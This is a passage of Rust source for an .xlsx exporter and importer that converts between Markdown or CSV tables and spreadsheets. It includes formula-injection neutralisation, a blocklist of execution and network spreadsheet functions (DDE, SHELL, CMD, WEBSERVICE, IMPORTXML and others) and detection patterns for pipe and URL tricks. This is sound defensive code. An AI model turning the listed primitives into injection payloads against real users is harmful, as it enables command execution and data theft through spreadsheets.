//! **GridCalc** — Native OOXML `.xlsx` spreadsheet exporter and importer.
//!
//! - **Crate / Layer:** `heyho-formats` (Document Interchange & Publishing Layer)
//! - **License:** Proprietary — All Rights Reserved (Copyright (c) 2026 Yonatan Ariel Wolberg)
//! - **Dependencies:** `0 external crates.io deps` (`heyho-core` + Rust `std` only)
//! - **Rootless & Safety Invariants:** Crate-wide `#![forbid(unsafe_code)]`; CSV/spreadsheet formula-injection neutralization on text cells (`=`, `+`, `-`, `@`); DDE/network/execution formula blocklist; bounded cached-formula evaluation (`MAX_FORMULA_EVAL_CELLS = 250_000`); OOXML `A`..`XFD` / `1..=1_048_576` bounds and verify-before-overwrite archive writes
//! - **Key Public APIs:** `spreadsheet_from_markdown_or_csv`, `parse_csv_records`, `neutralize_formula_text`, `parse_cell`, `parse_cell_with_policy`, `export_xlsx_bytes`, `write_xlsx_file`, `import_xlsx_bytes`, `import_xlsx_to_markdown`, `parse_a1`, `col_index_to_letters`
//!
//! Builds and imports SpreadsheetML `.xlsx` workbooks preserving live `<f>` formulas, cached `<v>` values, `xl/sharedStrings.xml`, top-row freeze panes, RFC 4180 multiline CSV parsing, and sanitized unique sheet names.

use crate::ir::{Block, CellValue, Sheet, Spreadsheet};
use crate::markdown::parse_markdown;
use heyho_core::error::{HeyHoError, Result};
use heyho_core::xml::{extract_attr, xml_escape, xml_unescape};
use heyho_core::zip::{reject_xml_dtd_and_entities, ZipReader, ZipWriter};
use std::collections::{BTreeMap, HashMap, HashSet};
use std::path::Path;

/// Excel maximum column count (`XFD` = 16,384).
const EXCEL_MAX_COLS: usize = 16_384;
/// Excel maximum row count (1,048,576).
const EXCEL_MAX_ROWS: usize = 1_048_576;
/// Maximum cells scanned during basic cached-formula evaluation.
const MAX_FORMULA_EVAL_CELLS: usize = 250_000;

const DANGEROUS_FORMULA_FUNCS: &[&str] = &[
    "DDE",
    "INFO",
    "SQL.REQUEST",
    "RTD",
    "REGISTER",
    "REGISTER.ID",
    "FILTERXML",
    "EUROCONVERT",
    "CALL",
    "EXEC",
    "SYSTEM",
    "SHELL",
    "CMD",
    "WEBSERVICE",
    "HYPERLINK",
    "IMPORTXML",
    "IMPORTDATA",
    "IMPORTFEED",
    "IMPORTHTML",
    "IMPORTRANGE",
    "CELL",
    "CUBEVALUE",
    "CUBEMEMBER",
    "CUBESET",
    "CUBERANKEDMEMBER",
    "CUBEMEMBERPROPERTY",
    "CUBEKPIMEMBER",
    "PY",
    "IMAGE",
    "TRANSLATE",
    "DETECTLANGUAGE",
    "COPILOT",
];

/// Builds a [`Spreadsheet`] from Markdown tables (or raw RFC 4180 CSV if no Markdown tables exist).
#[must_use]
pub fn spreadsheet_from_markdown_or_csv(input: &str) -> Spreadsheet {
    let clean = input.strip_prefix('\u{FEFF}').unwrap_or(input);
    let doc = parse_markdown(clean);
    let mut sheets = Vec::new();
    for (idx, block) in doc.blocks.iter().enumerate() {
        if let Block::Table(tbl) = block {
            let mut rows = Vec::new();
            rows.push(tbl.headers.iter().map(|h| parse_cell(h)).collect());
            for r in &tbl.rows {
                rows.push(r.iter().map(|c| parse_cell(c)).collect());
            }
            sheets.push(Sheet {
                name: format!("Table{}", idx + 1),
                rows,
                freeze_header_row: true,
            });
        }
    }
    if !sheets.is_empty() {
        return Spreadsheet { sheets };
    }

    // Fall back to RFC 4180 multiline-safe CSV parsing
    let raw_rows = parse_csv_records(clean, ',');
    let rows = raw_rows
        .into_iter()
        .filter(|r| !(r.len() == 1 && r[0].trim().is_empty()))
        .map(|r| r.into_iter().map(|c| parse_cell(&c)).collect())
        .collect();
    Spreadsheet {
        sheets: vec![Sheet {
            name: "Sheet1".to_string(),
            rows,
            freeze_header_row: true,
        }],
    }
}

/// Parses RFC 4180 delimited records (CSV or TSV), properly supporting multiline quoted fields.
#[must_use]
pub fn parse_csv_records(input: &str, delim: char) -> Vec<Vec<String>> {
    let clean = input.strip_prefix('\u{FEFF}').unwrap_or(input);
    let mut rows: Vec<Vec<String>> = Vec::new();
    let mut row: Vec<String> = Vec::new();
    let mut field = String::new();
    let mut in_quotes = false;
    let mut chars = clean.chars().peekable();

    while let Some(ch) = chars.next() {
        if in_quotes {
            match ch {
                '"' if chars.peek() == Some(&'"') => {
                    field.push('"');
                    chars.next();
                }
                '"' => in_quotes = false,
                c => field.push(c),
            }
        } else {
            match ch {
                '"' if field.is_empty() => in_quotes = true,
                c if c == delim => {
                    row.push(std::mem::take(&mut field));
                }
                '\r' => {
                    if chars.peek() == Some(&'\n') {
                        chars.next();
                    }
                    row.push(std::mem::take(&mut field));
                    rows.push(std::mem::take(&mut row));
                }
                '\n' => {
                    row.push(std::mem::take(&mut field));
                    rows.push(std::mem::take(&mut row));
                }
                c => field.push(c),
            }
        }
    }
    if !field.is_empty() || !row.is_empty() {
        row.push(field);
        rows.push(row);
    }
    rows
}

fn is_ignorable_formula_prefix_char(c: char) -> bool {
    c.is_whitespace()
        || c.is_control()
        || matches!(
            c,
            '\u{feff}'
                | '\u{00ad}'
                | '\u{061c}'
                | '\u{180e}'
                | '\u{200b}'..='\u{200f}'
                | '\u{202a}'..='\u{202e}'
                | '\u{2060}'..='\u{206f}'
        )
}

fn is_pure_finite_signed_number(raw: &str) -> bool {
    if raw.is_empty() || raw.chars().any(is_ignorable_formula_prefix_char) {
        return false;
    }
    if !matches!(raw.as_bytes().first(), Some(b'+' | b'-')) {
        return false;
    }
    matches!(raw.parse::<f64>(), Ok(n) if n.is_finite())
}

/// Neutralizes spreadsheet formula injection on raw text cells (`=`, `+`, `-`, `@`,
/// even when preceded by whitespace, ASCII/C1 control characters, BOM, or invisible
/// Unicode format characters) by prepending a single quote `'`, preserving only pure
/// finite signed numeric literals without trailing newlines or control characters.
#[must_use]
pub fn neutralize_formula_text(raw: &str) -> String {
    let trimmed = raw.trim_start_matches(is_ignorable_formula_prefix_char);
    if let Some(first) = trimmed.chars().next() {
        if matches!(first, '=' | '+' | '-' | '@') {
            if matches!(first, '+' | '-') && is_pure_finite_signed_number(raw) {
                return raw.to_string();
            }
            return format!("'{raw}");
        }
    }
    raw.to_string()
}

/// Returns true if a formula expression contains dangerous DDE, network, external-URI,
/// or execution primitives (including whitespace before `(` and arbitrary dotted prefixes
/// such as `_xlfn.WEBSERVICE`, `_xlfn._xlws.PY`, or `com.pkg.SQL.REQUEST`).
#[must_use]
fn is_dangerous_formula(expr: &str) -> bool {
    let upper = expr.to_ascii_uppercase();
    if upper.contains('|')
        || upper.contains("://")
        || upper.contains("#$")
        || upper.contains("MSEXCEL")
    {
        return true;
    }
    let no_ctrl: String = upper
        .chars()
        .filter(|c| !c.is_control() && !is_ignorable_formula_prefix_char(*c))
        .collect();
    if no_ctrl.contains('|')
        || no_ctrl.contains("://")
        || no_ctrl.contains("#$")
        || no_ctrl.contains("MSEXCEL")
    {
        return true;
    }

    // Scan every dotted-identifier token `[A-Za-z0-9_]+(?:\.[A-Za-z0-9_]+)*` and match
    // arbitrary dotted namespace prefixes followed by optional whitespace/control chars and `(`.
    let bytes = upper.as_bytes();
    let mut i = 0usize;
    while i < bytes.len() {
        if bytes[i].is_ascii_alphanumeric() || bytes[i] == b'_' {
            let start = i;
            while i < bytes.len()
                && (bytes[i].is_ascii_alphanumeric() || bytes[i] == b'_' || bytes[i] == b'.')
            {
                i += 1;
            }
            let token = upper[start..i].trim_end_matches('.');
            let rest = &upper[i..];
            let next_char = rest.chars().find(|c| !is_ignorable_formula_prefix_char(*c));
            if next_char == Some('(') {
                let is_blocked_fn = DANGEROUS_FORMULA_FUNCS.iter().any(|&func| {
                    token == func
                        || (token.len() > func.len()
                            && token.ends_with(func)
                            && token.as_bytes()[token.len() - func.len() - 1] == b'.')
                });
                if is_blocked_fn {
                    return true;
                }
            } else if next_char == Some('!') && (token == "CMD" || token.ends_with(".CMD")) {
                return true;
            }
        } else {
            let ch = upper[i..].chars().next().unwrap();
            i += ch.len_utf8();
        }
    }
    false
}

/// Parses a single string cell into a typed [`CellValue`] (recognizing safe `=...` formulas,
/// numbers, booleans, and text while blocking dangerous DDE/network formula injection and
/// preserving leading-zero identifiers like `"00123"`).
#[must_use]
pub fn parse_cell(raw: &str) -> CellValue {
    parse_cell_with_policy(raw, true)
}

/// Parses a cell with explicit control over whether `=...` formulas are permitted.
#[must_use]
pub fn parse_cell_with_policy(raw: &str, allow_formulas: bool) -> CellValue {
    let t = raw.trim();
    if t.is_empty() {
        return CellValue::Empty;
    }
    if let Some(expr) = t.strip_prefix('=') {
        let clean_expr = expr.trim();
        if allow_formulas && !clean_expr.is_empty() && !is_dangerous_formula(clean_expr) {
            return CellValue::Formula {
                expr: clean_expr.to_string(),
                cached: None,
            };
        }
        return CellValue::Text(t.to_string());
    }
    if t.eq_ignore_ascii_case("true") {
        return CellValue::Bool(true);
    }
    if t.eq_ignore_ascii_case("false") {
        return CellValue::Bool(false);
    }
    // Preserve leading-zero identifiers like "00123" as text
    let digits_only = t
        .strip_prefix('-')
        .or_else(|| t.strip_prefix('+'))
        .unwrap_or(t);
    let has_leading_zero_id = digits_only.len() > 1
        && digits_only.starts_with('0')
        && digits_only
            .as_bytes()
            .get(1)
            .is_some_and(u8::is_ascii_digit);
    if !has_leading_zero_id {
        if let Ok(n) = t.parse::<f64>() {
            if n.is_finite() {
                return CellValue::Number(n);
            }
        }
    }
    CellValue::Text(t.to_string())
}

/// Exports a [`Spreadsheet`] to valid native SpreadsheetML `.xlsx` bytes.
pub fn export_xlsx_bytes(book: &Spreadsheet) -> Result<Vec<u8>> {
    let default_sheets = vec![Sheet {
        name: "Sheet1".to_string(),
        rows: Vec::new(),
        freeze_header_row: true,
    }];
    let sheets = if book.sheets.is_empty() {
        &default_sheets
    } else {
        &book.sheets
    };

    let mut shared_strings: Vec<String> = Vec::new();
    let mut ss_index: HashMap<String, usize> = HashMap::new();
    let mut intern = |s: &str| -> usize {
        if let Some(&idx) = ss_index.get(s) {
            idx
        } else {
            let idx = shared_strings.len();
            shared_strings.push(s.to_string());
            ss_index.insert(s.to_string(), idx);
            idx
        }
    };

    let mut sheet_xmls = Vec::with_capacity(sheets.len());
    for (idx, sheet) in sheets.iter().enumerate() {
        sheet_xmls.push(build_sheet_xml(sheet, idx == 0, &mut intern));
    }

    let mut zip = ZipWriter::new();
    zip.add_deflated(
        "[Content_Types].xml",
        build_content_types(sheets.len()).as_bytes(),
    )?;
    zip.add_deflated("_rels/.rels", ROOT_RELS.as_bytes())?;
    zip.add_deflated("xl/workbook.xml", build_workbook_xml(sheets).as_bytes())?;
    zip.add_deflated(
        "xl/_rels/workbook.xml.rels",
        build_workbook_rels(sheets.len()).as_bytes(),
    )?;
    zip.add_deflated("xl/styles.xml", STYLES_XML.as_bytes())?;
    zip.add_deflated(
        "xl/sharedStrings.xml",
        build_shared_strings_xml(&shared_strings).as_bytes(),
    )?;
    for (idx, xml) in sheet_xmls.iter().enumerate() {
        zip.add_deflated(
            &format!("xl/worksheets/sheet{}.xml", idx + 1),
            xml.as_bytes(),
        )?;
    }
    zip.finish()
}

/// Atomically writes a verified `.xlsx` workbook to `out_path` (verify-before-overwrite).
pub fn write_xlsx_file(book: &Spreadsheet, out_path: &Path) -> Result<()> {
    let bytes = export_xlsx_bytes(book)?;
    crate::write_verified_archive_file(out_path, &bytes)?;
    Ok(())
}

/// Imports an `.xlsx` byte buffer into a [`Spreadsheet`], reading `xl/sharedStrings.xml`,
/// `xl/workbook.xml`, and `xl/worksheets/sheet*.xml` (supporting columns `A`..`XFD`).
pub fn import_xlsx_bytes(bytes: &[u8]) -> Result<Spreadsheet> {
    let zr = ZipReader::from_bytes(bytes)?;
    for entry in zr.entries() {
        let lower = entry.name.to_ascii_lowercase();
        if lower.ends_with(".xml")
            || lower.ends_with(".rels")
            || lower.ends_with(".xhtml")
            || lower.ends_with(".opf")
            || lower.ends_with(".ncx")
            || lower.ends_with(".scrivx")
        {
            reject_xml_dtd_and_entities(&entry.data, &entry.name)?;
        }
    }
    let shared_strings = zr
        .read_text("xl/sharedStrings.xml")
        .ok()
        .map(|xml| parse_shared_strings(&xml))
        .unwrap_or_default();

    let mut sheet_specs: Vec<(String, String)> = Vec::new();
    if let Ok(wb_xml) = zr.read_text("xl/workbook.xml") {
        let mut rel_targets: BTreeMap<String, String> = BTreeMap::new();
        if let Ok(rels_xml) = zr.read_text("xl/_rels/workbook.xml.rels") {
            let mut pos = 0usize;
            while let Some(rel) = rels_xml[pos..].find("<Relationship ") {
                let start = pos + rel;
                let Some(gt) = rels_xml[start..].find('>') else {
                    break;
                };
                let tag = &rels_xml[start..=start + gt];
                if let (Some(id), Some(target)) =
                    (extract_attr(tag, "Id"), extract_attr(tag, "Target"))
                {
                    let norm = if target.starts_with("xl/") {
                        target
                    } else {
                        format!("xl/{}", target.trim_start_matches('/'))
                    };
                    rel_targets.insert(id, norm);
                }
                pos = start + gt + 1;
            }
        }
        let mut pos = 0usize;
        while let Some(rel) = wb_xml[pos..].find("<sheet ") {
            let start = pos + rel;
            let Some(gt) = wb_xml[start..].find('>') else {
                break;
            };
            let tag = &wb_xml[start..=start + gt];
            let name = extract_attr(tag, "name")
                .unwrap_or_else(|| format!("Sheet{}", sheet_specs.len() + 1));
            let target = extract_attr(tag, "r:id")
                .and_then(|rid| rel_targets.get(&rid).cloned())
                .unwrap_or_else(|| format!("xl/worksheets/sheet{}.xml", sheet_specs.len() + 1));
            sheet_specs.push((name, target));
            pos = start + gt + 1;
        }
    }

    if sheet_specs.is_empty() {
        let mut paths: Vec<String> = zr
            .entries()
            .iter()
            .map(|e| e.name.clone())
            .filter(|n| n.starts_with("xl/worksheets/sheet") && n.ends_with(".xml"))
            .collect();
        paths.sort_by_key(|p| extract_trailing_num(p));
        for (idx, p) in paths.into_iter().enumerate() {
            sheet_specs.push((format!("Sheet{}", idx + 1), p));
        }
    }

    if sheet_specs.is_empty() {
        return Err(HeyHoError::InvalidFormat(
            "XLSX archive contains no worksheet XML entries".into(),
        ));
    }

    let mut sheets = Vec::new();
    for (name, target) in sheet_specs {
        let Ok(xml) = zr.read_text(&target) else {
            continue;
        };
        let rows = parse_worksheet_rows(&xml, &shared_strings);
        let freeze_header_row = xml.contains(r#"state="frozen""#);
        sheets.push(Sheet {
            name,
            rows,
            freeze_header_row,
        });
    }

    Ok(Spreadsheet { sheets })
}

/// Imports an `.xlsx` byte buffer directly into Markdown GFM tables (one section per worksheet).
pub fn import_xlsx_to_markdown(bytes: &[u8]) -> Result<String> {
    let book = import_xlsx_bytes(bytes)?;
    let mut sections = Vec::new();
    for sheet in &book.sheets {
        let mut block = format!("## {}\n\n", sheet.name);
        if sheet.rows.is_empty() {
            block.push_str("*(empty sheet)*");
            sections.push(block);
            continue;
        }
        let max_cols = sheet.rows.iter().map(Vec::len).max().unwrap_or(1).max(1);
        let format_row = |row: &[CellValue]| -> Vec<String> {
            let mut out = Vec::with_capacity(max_cols);
            for c in 0..max_cols {
                let s = match row.get(c) {
                    Some(CellValue::Text(t)) => t.clone(),
                    Some(CellValue::Number(n)) => format_num(*n),
                    Some(CellValue::Bool(b)) => {
                        if *b {
                            "TRUE".to_string()
                        } else {
                            "FALSE".to_string()
                        }
                    }
                    Some(CellValue::Formula {
                        cached: Some(v), ..
                    }) => format_num(*v),
                    Some(CellValue::Formula { expr, cached: None }) => format!("={expr}"),
                    Some(CellValue::Empty) | None => String::new(),
                };
                out.push(s.replace('|', "\\|").replace(['\r', '\n'], " "));
            }
            out
        };

        let header = format_row(&sheet.rows[0]);
        block.push_str(&format!("| {} |\n", header.join(" | ")));
        let sep: Vec<&str> = (0..max_cols).map(|_| "---").collect();
        block.push_str(&format!("| {} |\n", sep.join(" | ")));
        for r in sheet.rows.iter().skip(1) {
            let cells = format_row(r);
            block.push_str(&format!("| {} |\n", cells.join(" | ")));
        }
        sections.push(block.trim_end().to_string());
    }
    Ok(sections.join("\n\n") + "\n")
}

fn format_num(n: f64) -> String {
    if n.fract() == 0.0 && n.abs() < 1e15 {
        format!("{:.0}", n)
    } else {
        format!("{n}")
    }
}

fn extract_trailing_num(path: &str) -> usize {
    let digits: String = path
        .chars()
        .rev()
        .skip_while(|c| !c.is_ascii_digit())
        .take_while(char::is_ascii_digit)
        .collect();
    digits
        .chars()
        .rev()
        .collect::<String>()
        .parse::<usize>()
        .unwrap_or(0)
}

fn parse_shared_strings(xml: &str) -> Vec<String> {
    let mut strings = Vec::new();
    let mut pos = 0usize;
    while let Some(rel) = xml[pos..].find("<si") {
        let start = pos + rel;
        let Some(gt) = xml[start..].find('>') else {
            break;
        };
        if xml.as_bytes().get(start + gt.saturating_sub(1)) == Some(&b'/') {
            strings.push(String::new());
            pos = start + gt + 1;
            continue;
        }
        let body_start = start + gt + 1;
        let Some(end_rel) = xml[body_start..].find("</si>") else {
            break;
        };
        let chunk = &xml[body_start..body_start + end_rel];
        strings.push(collect_all_t_elements(chunk));
        pos = body_start + end_rel + "</si>".len();
    }
    strings
}

fn collect_all_t_elements(xml: &str) -> String {
    let mut out = String::new();
    let mut pos = 0usize;
    while let Some(rel) = xml[pos..].find("<t") {
        let start = pos + rel;
        let after = start + 2;
        if !matches!(xml.as_bytes().get(after), Some(b'>' | b' ' | b'/')) {
            pos = after;
            continue;
        }
        let Some(gt) = xml[start..].find('>') else {
            break;
        };
        if xml.as_bytes().get(start + gt.saturating_sub(1)) == Some(&b'/') {
            pos = start + gt + 1;
            continue;
        }
        let t_start = start + gt + 1;
        let Some(end_rel) = xml[t_start..].find("</t>") else {
            break;
        };
        out.push_str(&xml_unescape(&xml[t_start..t_start + end_rel]));
        pos = t_start + end_rel + "</t>".len();
    }
    out
}

fn parse_worksheet_rows(xml: &str, shared_strings: &[String]) -> Vec<Vec<CellValue>> {
    let mut rows: Vec<Vec<CellValue>> = Vec::new();
    let mut pos = 0usize;
    while let Some(rel) = xml[pos..].find("<row") {
        let start = pos + rel;
        if !matches!(xml.as_bytes().get(start + 4), Some(b'>' | b' ' | b'/')) {
            pos = start + 4;
            continue;
        }
        let Some(gt) = xml[start..].find('>') else {
            break;
        };
        if xml.as_bytes().get(start + gt.saturating_sub(1)) == Some(&b'/') {
            pos = start + gt + 1;
            continue;
        }
        let r_start = start + gt + 1;
        let Some(end_rel) = xml[r_start..].find("</row>") else {
            break;
        };
        let row_chunk = &xml[r_start..r_start + end_rel];
        let mut cells: Vec<CellValue> = Vec::new();
        let mut cpos = 0usize;
        while let Some(crel) = row_chunk[cpos..].find("<c") {
            let cstart = cpos + crel;
            if !matches!(
                row_chunk.as_bytes().get(cstart + 2),
                Some(b'>' | b' ' | b'/')
            ) {
                cpos = cstart + 2;
                continue;
            }
            let Some(cgt) = row_chunk[cstart..].find('>') else {
                break;
            };
            let open_tag = &row_chunk[cstart..=cstart + cgt];
            let self_closing =
                row_chunk.as_bytes().get(cstart + cgt.saturating_sub(1)) == Some(&b'/');
            let cell_inner = if self_closing {
                cpos = cstart + cgt + 1;
                ""
            } else {
                let inner_start = cstart + cgt + 1;
                let Some(cend_rel) = row_chunk[inner_start..].find("</c>") else {
                    break;
                };
                cpos = inner_start + cend_rel + "</c>".len();
                &row_chunk[inner_start..inner_start + cend_rel]
            };

            let col_idx = extract_attr(open_tag, "r")
                .and_then(|r| parse_a1(&r).map(|(c, _)| c))
                .unwrap_or(cells.len());
            if col_idx >= EXCEL_MAX_COLS {
                continue;
            }
            if cells.len() <= col_idx {
                cells.resize(col_idx + 1, CellValue::Empty);
            }

            let cell_type = extract_attr(open_tag, "t").unwrap_or_default();
            let v_val = extract_simple_tag(cell_inner, "v");
            let f_val = extract_simple_tag(cell_inner, "f");

            let val = match cell_type.as_str() {
                "s" => {
                    let s = v_val
                        .as_deref()
                        .and_then(|v| v.trim().parse::<usize>().ok())
                        .and_then(|idx| shared_strings.get(idx))
                        .cloned()
                        .unwrap_or_default();
                    CellValue::Text(s)
                }
                "inlineStr" => CellValue::Text(collect_all_t_elements(cell_inner)),
                "b" => CellValue::Bool(v_val.as_deref().map(str::trim) == Some("1")),
                "str" | "e" => CellValue::Text(v_val.unwrap_or_default()),
                _ => {
                    if let Some(expr) = f_val {
                        let cached = v_val
                            .as_deref()
                            .and_then(|v| v.trim().parse::<f64>().ok())
                            .filter(|n| n.is_finite());
                        CellValue::Formula { expr, cached }
                    } else if let Some(v) = v_val {
                        if let Ok(n) = v.trim().parse::<f64>() {
                            if n.is_finite() {
                                CellValue::Number(n)
                            } else {
                                CellValue::Text(v)
                            }
                        } else if v.is_empty() {
                            CellValue::Empty
                        } else {
                            CellValue::Text(v)
                        }
                    } else {
                        CellValue::Empty
                    }
                }
            };
            cells[col_idx] = val;
        }
        if !cells.is_empty() {
            rows.push(cells);
        }
        pos = r_start + end_rel + "</row>".len();
    }
    rows
}

fn extract_simple_tag(xml: &str, tag: &str) -> Option<String> {
    let open = format!("<{tag}");
    let close = format!("</{tag}>");
    let mut pos = 0usize;
    while let Some(rel) = xml[pos..].find(&open) {
        let start = pos + rel;
        let after = start + open.len();
        if !matches!(xml.as_bytes().get(after), Some(b'>' | b' ' | b'/')) {
            pos = after;
            continue;
        }
        let gt = xml[start..].find('>')?;
        if xml.as_bytes().get(start + gt.saturating_sub(1)) == Some(&b'/') {
            return Some(String::new());
        }
        let content_start = start + gt + 1;
        let end_rel = xml[content_start..].find(&close)?;
        return Some(xml_unescape(&xml[content_start..content_start + end_rel]));
    }
    None
}

fn build_sheet_xml<F>(sheet: &Sheet, is_first_sheet: bool, intern: &mut F) -> String
where
    F: FnMut(&str) -> usize,
{
    let mut rows_xml = String::new();
    for (r_idx, row) in sheet.rows.iter().enumerate() {
        if r_idx >= EXCEL_MAX_ROWS {
            break;
        }
        let r_num = r_idx + 1;
        rows_xml.push_str(&format!(r#"    <row r="{r_num}">"#));
        for (c_idx, cell) in row.iter().enumerate() {
            if c_idx >= EXCEL_MAX_COLS {
                break;
            }
            let col_ref = format!("{}{r_num}", col_index_to_letters(c_idx));
            let style_attr = if r_idx == 0 { r#" s="1""# } else { "" };
            match cell {
                CellValue::Empty => {}
                CellValue::Text(s) => {
                    let safe_text = neutralize_formula_text(s);
                    let si = intern(&safe_text);
                    rows_xml.push_str(&format!(
                        r#"<c r="{col_ref}" t="s"{style_attr}><v>{si}</v></c>"#
                    ));
                }
                CellValue::Number(n) => {
                    if n.is_finite() {
                        rows_xml
                            .push_str(&format!(r#"<c r="{col_ref}"{style_attr}><v>{n}</v></c>"#));
                    }
                }
                CellValue::Bool(b) => {
                    let v = if *b { 1 } else { 0 };
                    rows_xml.push_str(&format!(
                        r#"<c r="{col_ref}" t="b"{style_attr}><v>{v}</v></c>"#
                    ));
                }
                CellValue::Formula { expr, cached } => {
                    if is_dangerous_formula(expr) {
                        let safe_text = neutralize_formula_text(&format!("={expr}"));
                        let si = intern(&safe_text);
                        rows_xml.push_str(&format!(
                            r#"<c r="{col_ref}" t="s"{style_attr}><v>{si}</v></c>"#
                        ));
                    } else {
                        let computed = cached
                            .filter(|v| v.is_finite())
                            .or_else(|| evaluate_basic_formula(expr, &sheet.rows))
                            .filter(|v| v.is_finite());
                        let v_tag = computed.map(|v| format!("<v>{v}</v>")).unwrap_or_default();
                        rows_xml.push_str(&format!(
                            r#"<c r="{col_ref}"{style_attr}><f>{}</f>{v_tag}</c>"#,
                            xml_escape(expr)
                        ));
                    }
                }
            }
        }
        rows_xml.push_str("</row>\n");
    }

    let sel_attr = if is_first_sheet {
        r#" tabSelected="1""#
    } else {
        ""
    };
    let freeze_xml = if sheet.freeze_header_row {
        format!(
            r#"<sheetViews><sheetView{sel_attr} workbookViewId="0"><pane ySplit="1" topLeftCell="A2" activePane="bottomLeft" state="frozen"/></sheetView></sheetViews>"#
        )
    } else {
        format!(r#"<sheetViews><sheetView{sel_attr} workbookViewId="0"/></sheetViews>"#)
    };

    format!(
        r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">
  {freeze_xml}
  <sheetData>
{rows_xml}  </sheetData>
</worksheet>
"#
    )
}

/// Evaluates basic aggregate Excel formulas (`SUM`, `AVERAGE`, `MIN`, `MAX`, `COUNT`)
/// over A1:XFD1048576 ranges (clamped to populated sheet bounds to prevent OOM/hangs)
/// to populate cached `<v>` values alongside live `<f>` formulas.
fn evaluate_basic_formula(expr: &str, rows: &[Vec<CellValue>]) -> Option<f64> {
    if rows.is_empty() {
        return None;
    }
    let trimmed = expr.trim();
    let open = trimmed.find('(')?;
    let close = trimmed.rfind(')')?;
    // Prevent slice-inversion panic on malformed `=A1)+(B1`
    if close <= open {
        return None;
    }
    let func = trimmed[..open].trim().to_ascii_uppercase();
    let arg = trimmed[open + 1..close].trim();
    let (start_ref, end_ref) = arg.split_once(':')?;
    let (c1, r1) = parse_a1(start_ref)?;
    let (c2, r2) = parse_a1(end_ref)?;

    let r_start = r1.min(r2);
    // Clamp row/column scan strictly to populated sheet dimensions and enforce `MAX_FORMULA_EVAL_CELLS`
    // so full-column formulas like `SUM(A1:A1048576)` never allocate or spin across empty rows.
    let r_end = r1.max(r2).min(rows.len().saturating_sub(1));
    if r_start > r_end {
        return None;
    }
    let c_start = c1.min(c2);
    let c_end = c1.max(c2);

    let mut nums = Vec::new();
    let mut visited = 0usize;
    for row in &rows[r_start..=r_end] {
        if row.is_empty() || c_start >= row.len() {
            continue;
        }
        let row_c_end = c_end.min(row.len() - 1);
        for cell in &row[c_start..=row_c_end] {
            visited += 1;
            if visited > MAX_FORMULA_EVAL_CELLS {
                return None;
            }
            if let CellValue::Number(v) = cell {
                if v.is_finite() {
                    nums.push(*v);
                }
            }
        }
    }
    if nums.is_empty() {
        return None;
    }
    let res = match func.as_str() {
        "SUM" => Some(nums.iter().sum()),
        "AVERAGE" => Some(nums.iter().sum::<f64>() / nums.len() as f64),
        "MIN" => nums.into_iter().reduce(f64::min),
        "MAX" => nums.into_iter().reduce(f64::max),
        "COUNT" => Some(nums.len() as f64),
        _ => None,
    };
    res.filter(|v| v.is_finite())
}

/// Parses an Excel A1 cell coordinate (`A1`..`XFD1048576`) into zero-based `(col, row)`.
#[must_use]
pub fn parse_a1(cell_ref: &str) -> Option<(usize, usize)> {
    let s = cell_ref.trim().replace('$', "");
    let letters: String = s.chars().take_while(char::is_ascii_alphabetic).collect();
    let digits: String = s.chars().skip(letters.len()).collect();
    if letters.is_empty() || digits.is_empty() || letters.len() > 3 {
        return None;
    }
    if !digits.chars().all(|c| c.is_ascii_digit()) {
        return None;
    }
    let mut col = 0usize;
    for ch in letters.to_ascii_uppercase().bytes() {
        let digit = usize::from(ch - b'A' + 1);
        col = col.checked_mul(26)?.checked_add(digit)?;
    }
    let row = digits.parse::<usize>().ok()?;
    if row == 0 || col == 0 || col > EXCEL_MAX_COLS || row > EXCEL_MAX_ROWS {
        return None;
    }
    Some((col - 1, row - 1))
}

/// Converts a zero-based column index into Excel column letters (`0 -> A`, `25 -> Z`,
/// `26 -> AA`, `701 -> ZZ`, `702 -> AAA`, `16383 -> XFD`).
#[must_use]
pub fn col_index_to_letters(mut idx: usize) -> String {
    // Bijective base-26 (0-based): after emitting each remainder digit, decrement quotient by 1
    // before next step so 25 -> Z, 26 -> AA, and 16_383 -> XFD.
    let mut out = Vec::new();
    loop {
        out.push((b'A' + (idx % 26) as u8) as char);
        if idx < 26 {
            break;
        }
        idx = idx / 26 - 1;
    }
    out.into_iter().rev().collect()
}

fn sanitize_sheet_name(raw: &str, fallback_idx: usize, seen: &mut HashSet<String>) -> String {
    let mut cleaned: String = raw
        .chars()
        .filter(|&c| !matches!(c, ':' | '\\' | '/' | '?' | '*' | '[' | ']') && !c.is_control())
        .collect();
    cleaned = cleaned.trim().trim_matches('\'').to_string();
    if cleaned.is_empty() {
        cleaned = format!("Sheet{fallback_idx}");
    }
    let base: String = cleaned.chars().take(31).collect();
    if seen.insert(base.to_ascii_lowercase()) {
        return base;
    }
    for suffix in 2..=9999 {
        let suf = format!("_{suffix}");
        let max_prefix = 31usize.saturating_sub(suf.len());
        let cand: String = format!("{}{suf}", base.chars().take(max_prefix).collect::<String>());
        if seen.insert(cand.to_ascii_lowercase()) {
            return cand;
        }
    }
    format!("Sheet{fallback_idx}")
}

fn build_content_types(sheet_count: usize) -> String {
    let mut xml = String::from(
        r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/>
  <Override PartName="/xl/styles.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.styles+xml"/>
  <Override PartName="/xl/sharedStrings.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sharedStrings+xml"/>
"#,
    );
    for n in 1..=sheet_count {
        xml.push_str(&format!(
            r#"  <Override PartName="/xl/worksheets/sheet{n}.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>"#
        ));
        xml.push('\n');
    }
    xml.push_str("</Types>\n");
    xml
}

fn build_workbook_xml(sheets: &[Sheet]) -> String {
    let mut entries = String::new();
    let mut seen = HashSet::new();
    for (idx, sheet) in sheets.iter().enumerate() {
        let n = idx + 1;
        let name = sanitize_sheet_name(&sheet.name, n, &mut seen);
        entries.push_str(&format!(
            r#"    <sheet name="{}" sheetId="{n}" r:id="rIdSheet{n}"/>"#,
            xml_escape(&name)
        ));
        entries.push('\n');
    }
    format!(
        r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
